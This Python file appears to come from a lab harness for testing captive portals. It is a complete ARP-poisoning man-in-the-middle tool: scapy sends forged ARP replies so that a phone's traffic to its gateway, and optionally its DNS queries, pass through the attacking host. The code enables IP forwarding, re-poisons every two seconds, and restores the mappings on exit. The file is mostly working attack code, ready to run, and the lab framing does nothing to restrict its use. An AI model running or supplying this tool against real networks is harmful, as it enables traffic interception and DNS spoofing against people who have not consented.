"""Mode-B ARP poisoner for the captive-portal harness.

Puts this host in the path between the phone and the gateway so the phone's
traffic transits us, and additionally poisons the DNS resolver's IP so the
phone's captive-portal DNS queries land on our NIC (where dns_spoof.py's
Mode-B sniffer answers them).

Requires Npcap and an elevated shell.  Restores the real mappings and the
original IPv4-forwarding state on Ctrl+C / stop().  Modelled on the lab's
tested ``arp_mitm.py``.

    python lab/tools/portal/arp_spoof.py --phone 192.168.8.108 \\
        --gateway 192.168.8.1 --resolver 192.168.8.1 --dry-run
"""
from __future__ import annotations

import argparse
import pathlib
import subprocess
import sys
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
import _common as C  # noqa: E402


def ps(command: str, timeout: int = 60) -> str:
    """Run a PowerShell one-liner, return trimmed stdout.

    -NonInteractive + 60 s: the first *elevated* powershell launch on this
    box can exceed 30 s (cold Defender scan) — that timeout is exactly what
    killed the poisoner thread on the first live run.
    """
    r = subprocess.run(
        ["powershell", "-NoProfile", "-NonInteractive", "-Command", command],
        capture_output=True,
        text=True,
        timeout=timeout,
    )
    return (r.stdout or "").strip()


def forwarding_state(alias: str) -> str:
    # alias-based: self.iface is the Windows adapter name ("Ethernet"), so we
    # skip the IP->index lookup round-trip that timed out on run 1
    return ps(
        f"(Get-NetIPInterface -InterfaceAlias '{alias}' -AddressFamily IPv4)"
        ".Forwarding"
    )


def set_forwarding(alias: str, state: str) -> bool:
    r = subprocess.run(
        [
            "powershell",
            "-NoProfile",
            "-NonInteractive",
            "-Command",
            f"Set-NetIPInterface -InterfaceAlias '{alias}' "
            f"-AddressFamily IPv4 -Forwarding {state}",
        ],
        capture_output=True,
        text=True,
        timeout=60,
    )
    return r.returncode == 0


class ArpSpoofer:
    def __init__(
        self,
        phone: str,
        gateway: str,
        resolver: str | None = None,
        interval: float = 2.0,
        iface: str | None = None,
    ):
        try:
            from scapy.all import ARP, Ether, conf, get_if_hwaddr, getmacbyip, sendp
        except Exception as exc:  # noqa: BLE001
            raise SystemExit(f"scapy required for mode B: {exc}") from exc

        self._sendp = sendp
        self._Ether = Ether
        self._ARP = ARP

        route = conf.route.route(phone)
        self.iface = iface or str(route[0])
        self.our_ip = route[1]
        self.phone = phone
        self.gateway = gateway or route[2]
        if not self.gateway or self.gateway == "0.0.0.0":
            self.gateway = conf.route.route("8.8.8.8")[2]
        self.resolver = resolver
        self.interval = interval

        self.our_mac = get_if_hwaddr(self.iface)
        self.phone_mac = getmacbyip(phone)
        self.gateway_mac = getmacbyip(self.gateway)
        # The resolver only needs poisoning when it is a distinct host that the
        # phone would otherwise reach without us.
        self.resolver_mac = None
        if self.resolver and self.resolver not in (self.gateway, self.our_ip):
            self.resolver_mac = getmacbyip(self.resolver)

        self._stop = True
        self._forwarding_changed = False
        self._original_fwd = ""

    def resolve_ok(self) -> bool:
        return bool(self.phone_mac and self.gateway_mac)

    def stop(self) -> None:
        """Ask the poison loop to exit.  Call before restore() at teardown:
        restore alone races the 2 s loop, which would re-poison once more
        after the mappings were fixed."""
        self._stop = True

    def describe(self) -> str:
        lines = [
            f"iface={self.iface} our={self.our_ip} {self.our_mac}",
            f"phone={self.phone} {self.phone_mac}",
            f"gateway={self.gateway} {self.gateway_mac}",
        ]
        if self.resolver:
            lines.append(
                f"resolver={self.resolver} {self.resolver_mac or '(on-path via gateway)'}"
            )
        return "\n".join(lines)

    # -- forwarding -------------------------------------------------------
    def enable_forwarding(self) -> bool:
        alias = self.iface
        last: Exception | None = None
        for attempt in (1, 2, 3):
            try:
                self._original_fwd = forwarding_state(alias)
                break
            except subprocess.TimeoutExpired as exc:
                last = exc
                print(f"[!] powershell timeout on '{alias}' "
                      f"(attempt {attempt}/3)", flush=True)
        else:
            print(f"[!] interface query failed: {last}; run elevated?",
                  flush=True)
            return False
        if self._original_fwd == "Enabled":
            print("[*] IPv4 forwarding already enabled")
            return True
        if set_forwarding(alias, "Enabled"):
            self._forwarding_changed = True
            print("[*] IPv4 forwarding enabled")
            return True
        print("[!] could not enable forwarding (needs admin); traffic would drop")
        return False

    # -- poison / restore -------------------------------------------------
    def _poison_once(self) -> None:
        # phone thinks gateway -> us
        self._sendp(
            self._Ether(dst=self.phone_mac)
            / self._ARP(op=2, psrc=self.gateway, pdst=self.phone,
                        hwsrc=self.our_mac, hwdst=self.phone_mac),
            iface=self.iface, verbose=False,
        )
        # gateway thinks phone -> us
        self._sendp(
            self._Ether(dst=self.gateway_mac)
            / self._ARP(op=2, psrc=self.phone, pdst=self.gateway,
                        hwsrc=self.our_mac, hwdst=self.gateway_mac),
            iface=self.iface, verbose=False,
        )
        # phone thinks resolver -> us (so its DNS reaches our sniffer)
        if self.resolver_mac:
            self._sendp(
                self._Ether(dst=self.phone_mac)
                / self._ARP(op=2, psrc=self.resolver, pdst=self.phone,
                            hwsrc=self.our_mac, hwdst=self.phone_mac),
                iface=self.iface, verbose=False,
            )

    def _restore_once(self) -> None:
        self._sendp(
            self._Ether(dst=self.phone_mac)
            / self._ARP(op=2, psrc=self.gateway, pdst=self.phone,
                        hwsrc=self.gateway_mac, hwdst=self.phone_mac),
            iface=self.iface, verbose=False,
        )
        self._sendp(
            self._Ether(dst=self.gateway_mac)
            / self._ARP(op=2, psrc=self.phone, pdst=self.gateway,
                        hwsrc=self.phone_mac, hwdst=self.gateway_mac),
            iface=self.iface, verbose=False,
        )
        if self.resolver_mac:
            self._sendp(
                self._Ether(dst=self.phone_mac)
                / self._ARP(op=2, psrc=self.resolver, pdst=self.phone,
                            hwsrc=self.resolver_mac, hwdst=self.phone_mac),
                iface=self.iface, verbose=False,
            )

    def restore(self, rounds: int = 5) -> None:
        print("[*] restoring ARP mappings")
        for _ in range(rounds):
            self._restore_once()
            time.sleep(0.2)
        if self._forwarding_changed:
            set_forwarding(self.iface, self._original_fwd or "Disabled")
            print(f"[*] forwarding restored to {self._original_fwd or 'Disabled'}")

    def run(self, duration: float = 0.0, dry_run: bool = False) -> None:
        if not self.resolve_ok():
            raise SystemExit("[!] could not resolve MACs; is the phone on this L2 segment?")
        print("[*] " + self.describe().replace("\n", "\n[*] "))
        if dry_run:
            print("[dry-run] would poison phone<->gateway (+resolver) every",
                  self.interval, "s")
            return
        if not self.enable_forwarding():
            # print + return, NOT SystemExit: inside a thread the exception
            # message is swallowed and the operator would see nothing
            print("[!] forwarding unavailable; refusing to poison "
                  "(no ARP sent)", flush=True)
            return

        log = C.log_file("arp-spoof")
        handle = log.open("w", encoding="utf-8")
        self._stop = False
        started = time.time()
        print("[*] poisoning; Ctrl+C restores and exits")
        try:
            while not self._stop:
                self._poison_once()
                handle.write(f"{C.now_iso()} poisoned {self.phone} <-> {self.gateway}\n")
                handle.flush()
                if duration and time.time() - started >= duration:
                    break
                time.sleep(self.interval)
        except KeyboardInterrupt:
            print("\n[*] interrupted")
        finally:
            self._stop = True
            self.restore()
            handle.close()
            print(f"[*] log={log}")


def main() -> int:
    C.setup_console()
    ap = argparse.ArgumentParser(description="Mode-B ARP poisoner for the portal harness")
    ap.add_argument("--phone", required=True)
    ap.add_argument("--gateway", default=None)
    ap.add_argument("--resolver", default=None)
    ap.add_argument("--iface", default=None)
    ap.add_argument("--interval", type=float, default=2.0)
    ap.add_argument("--duration", type=float, default=0.0)
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    spoofer = ArpSpoofer(
        phone=args.phone,
        gateway=args.gateway,
        resolver=args.resolver,
        interval=args.interval,
        iface=args.iface,
    )
    spoofer.run(duration=args.duration, dry_run=args.dry_run)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
